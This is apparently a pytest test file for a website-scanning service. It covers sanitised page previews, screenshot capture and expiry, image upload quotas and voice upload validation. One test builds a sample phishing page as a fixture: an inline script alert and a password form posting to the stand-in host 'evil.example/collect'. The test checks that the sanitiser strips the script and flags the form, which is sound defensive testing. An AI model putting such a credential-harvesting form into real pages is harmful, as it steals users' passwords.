"""Page preview, temporary screenshots and assistant image/voice endpoints."""
from __future__ import annotations

import io
from datetime import timedelta
from types import SimpleNamespace

import pytest
from PIL import Image

from app.core.config import settings
from app.db.base import utcnow
from app.db.session import SessionLocal
from app.main import app
from app.models.media import ScanScreenshot
from app.models.scan import Scan
from app.services import screenshot_service
from app.services.url_validation_service import Target
from app.services.website_content_service import build_preview
from tests.conftest import CSRFClient

PNG_BYTES = b"not really a png"


def _png(size: int = 32) -> bytes:
    buffer = io.BytesIO()
    Image.new("RGB", (size, size), (20, 120, 200)).save(buffer, format="PNG")
    return buffer.getvalue()


def _scan_for(user_id: str, url: str = "https://93.184.216.34/") -> str:
    with SessionLocal() as db:
        scan = Scan(
            user_id=user_id,
            target_url=url,
            normalized_url=url,
            final_url=url,
            domain="93.184.216.34",
            scheme="https",
            risk_score=12,
            risk_band="low",
            verdict="no_major_threats",
            verdict_label="No Major Threats Detected",
            summary="Automated checks found no major indicators.",
            status="completed",
            duration_ms=900,
            technical={
                "content": {
                    "preview": {
                        "title": "Example page",
                        "description": "A page for testing.",
                        "language": "en",
                        "headings": [{"level": 1, "text": "Welcome"}],
                        "text": "Visible body text.",
                        "links": [],
                        "resource_domains": [],
                        "forms": [],
                        "canonical_url": None,
                        "favicon_url": None,
                        "http_status": 200,
                        "final_url": url,
                        "observations": ["The page title is \"Example page\"."],
                    }
                }
            },
            checks_performed=["Website content analysis"],
            unavailable_checks=[],
            recommendations=[],
        )
        db.add(scan)
        db.commit()
        db.refresh(scan)
        return scan.id


def test_preview_returns_sanitised_content(user_client):
    scan_id = _scan_for(user_client.user_id)
    response = user_client.get(f"/api/v1/scans/{scan_id}/preview")
    assert response.status_code == 200, response.text
    body = response.json()
    assert body["available"] is True
    assert body["title"] == "Example page"
    assert body["text"] == "Visible body text."
    assert body["observations"]


def test_preview_unavailable_is_explicit(user_client):
    with SessionLocal() as db:
        scan = Scan(
            user_id=user_client.user_id,
            target_url="https://93.184.216.34/",
            normalized_url="https://93.184.216.34/",
            domain="93.184.216.34",
            scheme="https",
            verdict_label="No Major Threats Detected",
            summary="No page was fetched.",
            status="partial",
            duration_ms=10,
            technical={},
            checks_performed=[],
            unavailable_checks=["Website content analysis"],
            recommendations=[],
        )
        db.add(scan)
        db.commit()
        scan_id = scan.id
    body = user_client.get(f"/api/v1/scans/{scan_id}/preview").json()
    assert body["available"] is False
    assert body["reason"]
    assert body["limitations"] == ["Website content analysis"]


def test_build_preview_strips_scripts_and_query_strings():
    html = """
    <html lang="en"><head>
      <title>Login</title>
      <meta name="description" content="Sign in">
      <link rel="canonical" href="https://example.com/page?token=secret">
      <script>alert('x')</script>
    </head><body>
      <h1>Sign in</h1>
      <a href="/next?session=abc">Continue</a>
      <form action="https://evil.example/collect?key=1" method="post">
        <input type="password" name="password">
      </form>
    </body></html>
    """
    target = Target(
        raw="https://example.com",
        url="https://example.com/",
        scheme="https",
        host="example.com",
        port=443,
        path="/",
        query="",
        registrable_domain="example.com",
    )
    fetch = SimpleNamespace(final_url="https://example.com/", status_code=200)
    from bs4 import BeautifulSoup

    soup = BeautifulSoup(html, "html.parser")
    forms = [
        {
            "action": "https://evil.example/collect?key=1",
            "method": "post",
            "action_host": "evil.example",
            "has_password": True,
            "external_action": True,
        }
    ]
    preview = build_preview(target, fetch, soup, "Sign in Continue", forms)
    assert preview["title"] == "Login"
    assert "alert" not in preview["text"]
    assert all("?" not in link["url"] for link in preview["links"])
    assert preview["canonical_url"] == "https://example.com/page"
    assert preview["forms"][0]["has_password"] is True
    assert preview["forms"][0]["external_action"] is True


def test_screenshot_unavailable_without_renderer(user_client):
    scan_id = _scan_for(user_client.user_id)
    response = user_client.post(f"/api/v1/scans/{scan_id}/screenshot")
    assert response.status_code == 503
    assert response.json()["error"]["code"] == "screenshot_unavailable"


def test_screenshot_capture_and_private_access(user_client, monkeypatch):
    scan_id = _scan_for(user_client.user_id)
    monkeypatch.setattr(settings, "screenshot_enabled", True)
    monkeypatch.setattr(settings, "screenshot_provider_url", "https://renderer.invalid/capture")

    async def fake_renderer(url: str):
        assert url.startswith("https://93.184.216.34")
        return _png(), "image/png"

    monkeypatch.setattr(screenshot_service, "_request_renderer", fake_renderer)
    created = user_client.post(f"/api/v1/scans/{scan_id}/screenshot")
    assert created.status_code == 201, created.text
    data = created.json()
    assert data["image_url"].endswith(f"/scans/{scan_id}/screenshot")
    assert data["expires_at"]

    image = user_client.get(f"/api/v1/scans/{scan_id}/screenshot")
    assert image.status_code == 200
    assert image.headers["cache-control"] == "no-store, private"
    assert image.headers["x-content-type-options"] == "nosniff"
    assert image.content.startswith(b"\x89PNG")

    removed = user_client.delete(f"/api/v1/scans/{scan_id}/screenshot")
    assert removed.status_code == 200
    assert user_client.get(f"/api/v1/scans/{scan_id}/screenshot").status_code == 404


def test_expired_screenshot_is_not_served(user_client, monkeypatch):
    scan_id = _scan_for(user_client.user_id)
    with SessionLocal() as db:
        record = ScanScreenshot(
            scan_id=scan_id,
            user_id=user_client.user_id,
            stored_name="expired.png",
            content_type="image/png",
            size_bytes=10,
            expires_at=utcnow() - timedelta(minutes=1),
        )
        db.add(record)
        db.commit()
    assert user_client.get(f"/api/v1/scans/{scan_id}/screenshot").status_code == 404


def test_image_quota_is_five_per_day_and_rejections_do_not_consume(user_client):
    status = user_client.get("/api/v1/assistant/status").json()
    assert status["image_quota"]["limit"] == 5
    assert status["image_quota"]["remaining"] == 5

    bad = user_client.post(
        "/api/v1/assistant/images",
        files={"file": ("fake.png", PNG_BYTES, "image/png")},
    )
    assert bad.status_code == 422
    assert bad.json()["error"]["code"] == "file_signature_mismatch"
    assert user_client.get("/api/v1/assistant/images/quota").json()["remaining"] == 5

    for index in range(5):
        response = user_client.post(
            "/api/v1/assistant/images",
            files={"file": (f"photo-{index}.png", _png(), "image/png")},
        )
        assert response.status_code == 201, response.text
        assert response.json()["quota"]["remaining"] == 4 - index

    blocked = user_client.post(
        "/api/v1/assistant/images",
        files={"file": ("photo.png", _png(), "image/png")},
    )
    assert blocked.status_code == 429
    assert "5 image uploads" in blocked.json()["error"]["message"]


def test_uploaded_image_is_private_to_its_owner(user_client, register_user):
    upload = user_client.post(
        "/api/v1/assistant/images",
        files={"file": ("own.png", _png(), "image/png")},
    )
    assert upload.status_code == 201
    image_id = upload.json()["id"]
    assert user_client.get(f"/api/v1/assistant/images/{image_id}").status_code == 200

    with CSRFClient(app) as other:
        register_user(other)
        assert other.get(f"/api/v1/assistant/images/{image_id}").status_code == 404


def test_chat_with_image_reports_unavailable_instead_of_guessing(user_client):
    upload = user_client.post(
        "/api/v1/assistant/images",
        files={"file": ("own.png", _png(), "image/png")},
    )
    image_id = upload.json()["id"]
    response = user_client.post(
        "/api/v1/assistant/chat",
        json={"message": "What does this show?", "image_id": image_id},
    )
    assert response.status_code == 503
    assert response.json()["error"]["code"] == "image_analysis_unavailable"


def test_voice_upload_is_validated_then_reported_unavailable(user_client):
    wrong = user_client.post(
        "/api/v1/assistant/voice",
        files={"file": ("voice.webm", b"not audio", "audio/webm")},
    )
    assert wrong.status_code == 422
    assert wrong.json()["error"]["code"] == "file_signature_mismatch"

    webm = b"\x1a\x45\xdf\xa3" + b"\x00" * 64
    response = user_client.post(
        "/api/v1/assistant/voice",
        files={"file": ("voice.webm", webm, "audio/webm")},
    )
    assert response.status_code == 503
    assert response.json()["error"]["code"] == "transcription_unavailable"


@pytest.fixture(autouse=True)
def _clean_media(monkeypatch, tmp_path):
    monkeypatch.setattr(settings, "media_root", str(tmp_path))
    yield
